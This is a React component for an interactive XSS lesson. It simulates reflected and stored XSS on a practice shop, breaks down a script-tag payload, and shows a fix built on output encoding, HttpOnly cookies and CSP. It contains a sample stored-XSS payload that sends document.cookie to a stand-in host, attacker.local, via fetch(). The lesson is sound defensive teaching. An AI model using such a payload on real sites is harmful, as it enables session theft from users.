import React, { useState } from 'react';
import { StorySection, WriteupQuiz } from './WriteupTemplate';

function escHtml(s) {
  return s
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;');
}

const PARTS = [
  ['<script>', 'Opens an executable HTML script element instead of rendering plain text.'],
  [
    'alert(document.domain)',
    'Runs JavaScript inside the victim’s authenticated session, with access to the DOM, local storage, and non-HttpOnly cookies.'
  ],
  ['</script>', 'Closes the script element so the browser parses and executes the injected code.']
];

const QUIZ_OPTIONS = [
  {
    label: 'Blocking the word "alert"',
    feedback: 'Not enough. Attackers can still use other functions or event handlers like onerror.'
  },
  {
    label: 'Context-aware output encoding + strict CSP',
    feedback: 'Yes. Encoding turns tags into plain text, and CSP restricts script execution.'
  },
  {
    label: 'Hiding the search box with CSS',
    feedback: 'Not enough. The server still reflects unencoded input in the HTML response.'
  }
];

const STORED_ATTACK =
  "<script>fetch('https://attacker.local/steal?c=' + encodeURIComponent(document.cookie));</script>";

export default function XssWriteup() {
  const [fixed, setFixed] = useState(false);

  // Mission 1: Reflected XSS
  const [searchInput, setSearchInput] = useState('');
  const [searchResult, setSearchResult] = useState({
    state: 'idle',
    text: 'Search results appear here.',
    explain: ''
  });

  // Take it apart
  const [activePart, setActivePart] = useState(0);

  // Mission 2: Stored XSS
  const [commentInput, setCommentInput] = useState('Great write-up!');
  const [commentResult, setCommentResult] = useState({
    state: 'idle',
    text: 'Admin has not viewed the comment yet.',
    explain: ''
  });

  const hasXssSyntax = (val) => /<[^>]+>|on\w+\s*=/i.test(val);
  const isReflectedXss = !fixed && hasXssSyntax(searchInput);
  const isStoredXss = !fixed && hasXssSyntax(commentInput);

  const reflectedHtml = fixed
    ? `Results for: ${escHtml(searchInput)}`
    : isReflectedXss
    ? `Results for: <mark>${escHtml(searchInput)}</mark>`
    : `Results for: ${escHtml(searchInput)}`;

  const storedHtml = fixed
    ? `<div class="comment">${escHtml(commentInput)}</div>\n<!-- HttpOnly cookie + CSP active -->`
    : isStoredXss
    ? `<div class="comment"><mark>${escHtml(commentInput)}</mark></div>`
    : `<div class="comment">${escHtml(commentInput)}</div>`;

  const handleSearch = () => {
    if (isReflectedXss) {
      setSearchResult({
        state: 'pwn',
        text: 'Script executed in browser: alert(document.domain)',
        explain: 'The server echoed raw HTML tags directly into the response.'
      });
    } else if (fixed && hasXssSyntax(searchInput)) {
      setSearchResult({
        state: 'safe',
        text: `Results for: ${searchInput}`,
        explain: 'Angle brackets were encoded as &lt; and &gt;, so the browser shows plain text.'
      });
    } else {
      setSearchResult({
        state: 'normal',
        text: searchInput.trim() ? `No items matching "${searchInput}".` : 'Enter a search term.',
        explain: ''
      });
    }
  };

  const handlePostComment = () => {
    if (isStoredXss) {
      setCommentResult({
        state: 'pwn',
        text: 'Admin viewed comment -> session cookie sent to attacker.local!',
        explain: 'The payload was stored in the database and ran in the administrator’s session.'
      });
    } else if (fixed && hasXssSyntax(commentInput)) {
      setCommentResult({
        state: 'safe',
        text: 'Comment displayed harmlessly as plain text. HttpOnly blocks document.cookie.',
        explain: 'Output encoding neutralized the tag, and HttpOnly + CSP block cookie theft.'
      });
    } else {
      setCommentResult({
        state: 'normal',
        text: `Posted: "${commentInput}"`,
        explain: ''
      });
    }
  };

  const handleToggleFix = () => {
    setFixed((prev) => !prev);
    setSearchResult({ state: 'reset', text: 'Try searching again.', explain: '' });
    setCommentResult({ state: 'reset', text: 'Try posting again.', explain: '' });
  };

  return (
    <div className="story-view">
      {/* Intro */}
      <StorySection chapter="The idea" num="Injection · try it yourself" className="story-intro">
        <h1>The page that runs what you type</h1>
        <p className="story-lede">
          Malicious JavaScript gets injected into a web page and executes in the browsers of
          visiting users.
        </p>

        <div className="story-two story-stage">
          <div className="card">
            <span className="mono" style={{ color: 'var(--bad)' }}>RED TEAM</span>
            <p className="story-why" style={{ marginTop: '8px' }}>
              Inject script tags to steal session cookies, capture keystrokes, or redirect users to
              credential harvesting sites.
            </p>
          </div>
          <div className="card">
            <span className="mono" style={{ color: 'var(--ok)' }}>BLUE TEAM</span>
            <p className="story-why" style={{ marginTop: '8px' }}>
              Contextually encode all user output before rendering and enforce strict Content
              Security Policy (CSP).
            </p>
          </div>
        </div>
      </StorySection>

      {/* Mission 1 */}
      <StorySection chapter="Mission 1" num="Mission 1">
        <h2>Reflected XSS: turn a search box into a script</h2>
        <div className="story-two" style={{ alignItems: 'start' }}>
          <div className="story-site">
            <div className="url">practice-shop.example/search</div>
            <div className="in">
              <input
                aria-label="Search query"
                placeholder="search products"
                value={searchInput}
                onChange={(e) => setSearchInput(e.target.value)}
              />
              <button type="button" onClick={handleSearch}>
                Search
              </button>
              <div className="row">
                <button
                  type="button"
                  className="hint"
                  onClick={() => setSearchInput('lamp')}
                >
                  Try lamp
                </button>
                <button
                  type="button"
                  className="hint"
                  onClick={() => setSearchInput('<script>alert(document.domain)</script>')}
                >
                  Show me the trick
                </button>
              </div>
              <div
                className={`story-out ${searchResult.state === 'pwn' ? 'pwn' : ''}`}
                aria-live="polite"
              >
                {searchResult.text}
              </div>
            </div>
          </div>

          <div>
            <b>What the browser receives</b>
            <pre
              className="story-pre"
              style={{ whiteSpace: 'pre-wrap', wordBreak: 'break-word' }}
              dangerouslySetInnerHTML={{ __html: reflectedHtml }}
            />
            <p style={{ marginTop: '10px' }}>{searchResult.explain}</p>
          </div>
        </div>
      </StorySection>

      {/* Take it apart */}
      <StorySection chapter="Read the attack" num="Take it apart">
        <h2>Three pieces of a script tag</h2>
        <p>Tap each piece.</p>
        <div className="story-parts">
          {PARTS.map(([label], i) => (
            <button
              key={label}
              type="button"
              className="btn"
              aria-pressed={activePart === i}
              onClick={() => setActivePart(i)}
            >
              {label}
            </button>
          ))}
        </div>
        <p className="story-say" aria-live="polite">
          {PARTS[activePart][1]}
        </p>
      </StorySection>

      {/* Mission 2 */}
      <StorySection chapter="Mission 2" num="Mission 2">
        <h2>Stored XSS: leave a script in a comment</h2>
        <p>
          Instead of bouncing off one URL, the payload is saved in the database and runs whenever
          another user or administrator opens the page.
        </p>
        <div className="story-two" style={{ alignItems: 'start' }}>
          <div className="story-site">
            <div className="url">practice-shop.example/comments</div>
            <div className="in">
              <input
                aria-label="Comment body"
                value={commentInput}
                onChange={(e) => setCommentInput(e.target.value)}
              />
              <button type="button" onClick={handlePostComment}>
                Post comment
              </button>
              <div className="row">
                <button
                  type="button"
                  className="hint"
                  onClick={() => setCommentInput(STORED_ATTACK)}
                >
                  Load the attack
                </button>
              </div>
              <div
                className={`story-out ${commentResult.state === 'pwn' ? 'pwn' : ''}`}
                aria-live="polite"
              >
                {commentResult.text}
              </div>
            </div>
          </div>

          <div>
            <b>Stored HTML rendered to admin</b>
            <pre
              className="story-pre"
              style={{ whiteSpace: 'pre-wrap', wordBreak: 'break-word' }}
              dangerouslySetInnerHTML={{ __html: storedHtml }}
            />
            <p style={{ marginTop: '10px' }}>{commentResult.explain}</p>
          </div>
        </div>
      </StorySection>

      {/* DOM XSS */}
      <StorySection chapter="Three types" num="DOM XSS">
        <h2>Stored, Reflected, and DOM-based</h2>
        <div className="story-three">
          <div className="card">
            <h3>1. Stored XSS</h3>
            <p className="story-why">
              Saved in the database (blog comment or profile field) and executes when others view
              it.
            </p>
          </div>
          <div className="card">
            <h3>2. Reflected XSS</h3>
            <p className="story-why">
              Delivered inside a request parameter (<code>GET /search?q=...</code>) and echoed
              immediately.
            </p>
          </div>
          <div className="card">
            <h3>3. DOM-based XSS</h3>
            <p className="story-why">
              Client-side JavaScript passes an untrusted source (like <code>location.hash</code>)
              into an unsafe sink (like <code>innerHTML</code> or <code>eval()</code>).
            </p>
          </div>
        </div>
      </StorySection>

      {/* Fix it */}
      <StorySection chapter="The fix" num="Stop it">
        <h2>Encode output, set HttpOnly, and enforce CSP</h2>
        <p className="story-why">
          Escape characters like <code>&lt;</code>, <code>&gt;</code>, <code>&amp;</code>,{' '}
          <code>&quot;</code>, and <code>&apos;</code> so the browser renders text instead of tags,
          mark session cookies <code>HttpOnly</code>, and restrict scripts with CSP.
        </p>

        <div style={{ margin: '18px 0' }}>
          <button
            type="button"
            className="btn p"
            style={{ whiteSpace: 'normal' }}
            aria-pressed={fixed}
            onClick={handleToggleFix}
          >
            {fixed
              ? 'Defense ON: Encoding + HttpOnly + CSP'
              : 'Flip the fix: Encode output + HttpOnly + CSP'}
          </button>
        </div>

        <WriteupQuiz
          question="Which defence stops XSS even when user input contains <script>?"
          options={QUIZ_OPTIONS}
        />
      </StorySection>
    </div>
  );
}
